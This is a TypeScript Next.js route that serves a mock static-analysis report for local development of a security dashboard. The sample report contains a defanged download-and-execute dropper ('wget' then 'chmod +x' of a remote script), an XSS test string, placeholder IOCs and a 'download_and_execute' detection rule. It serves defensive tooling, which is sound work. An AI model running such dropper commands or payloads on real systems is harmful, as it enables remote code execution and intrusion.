import { NextRequest, NextResponse } from "next/server"

/**
 * Local-dev stand-in for gideon's stored static analysis, next to the mock re-run route (see
 * there for the modes and how to turn it on; 404 otherwise, including in production builds).
 * `old` has no such route and `unavailable` no reports; a hash starting with "0" has none.
 */
const enabled = () => process.env.NODE_ENV === "development" && process.env.DASHBOARD_DEV_MOCK_ANALYST === "1"
const fail = (error: string, status: number) => NextResponse.json({ error }, { status })

export async function GET(req: NextRequest, { params }: { params: Promise<{ mode: string; sha256: string }> }) {
  if (!enabled()) return fail("not found", 404)
  const { mode, sha256 } = await params
  if (mode === "old") return new NextResponse("404 page not found\n", { status: 404 })
  const token = process.env.GIDEON_ANALYST_TOKEN ?? ""
  if (!token || req.nextUrl.search || req.headers.get("authorization") !== `Bearer ${token}`) return new NextResponse("unauthorized\n", { status: 401 })
  if (mode === "unavailable") return fail("analysis_unavailable", 503)
  if (sha256.startsWith("0")) return fail("no_report", 404)
  return NextResponse.json({
    fileType: "shell script",
    mimeType: "text/x-shellscript",
    size: 1234,
    truncated: false,
    sha256,
    sha1: "cd".repeat(20),
    md5: "ef".repeat(16),
    ssdeep: "",
    entropy: 4.87,
    strings: ["#!/bin/sh", "wget hxxp://files[.]example[.]net/x.sh", "chmod +x x.sh", "<script>alert(1)</script>"],
    stringsTotal: 12,
    iocs: {
      urls: ["hxxp://files[.]example[.]net/x.sh"],
      ips: ["192[.]0[.]2[.]1"],
      domains: ["files[.]example[.]net"],
      emails: ["ops@example[.]test"],
      keywords: ["command:wget", "command:chmod"],
    },
    riskScore: 40,
    riskReasons: ["is a script (+5)", "contains URL (+10)", "contains IP address (+5)", "uses 2 dropper commands (+10)", "matches rule download_and_execute (+10)"],
    riskFactors: [{ factor: "script", points: 5 }],
    analyzedAt: new Date().toISOString(),
    analyzerVersion: "1",
  })
}
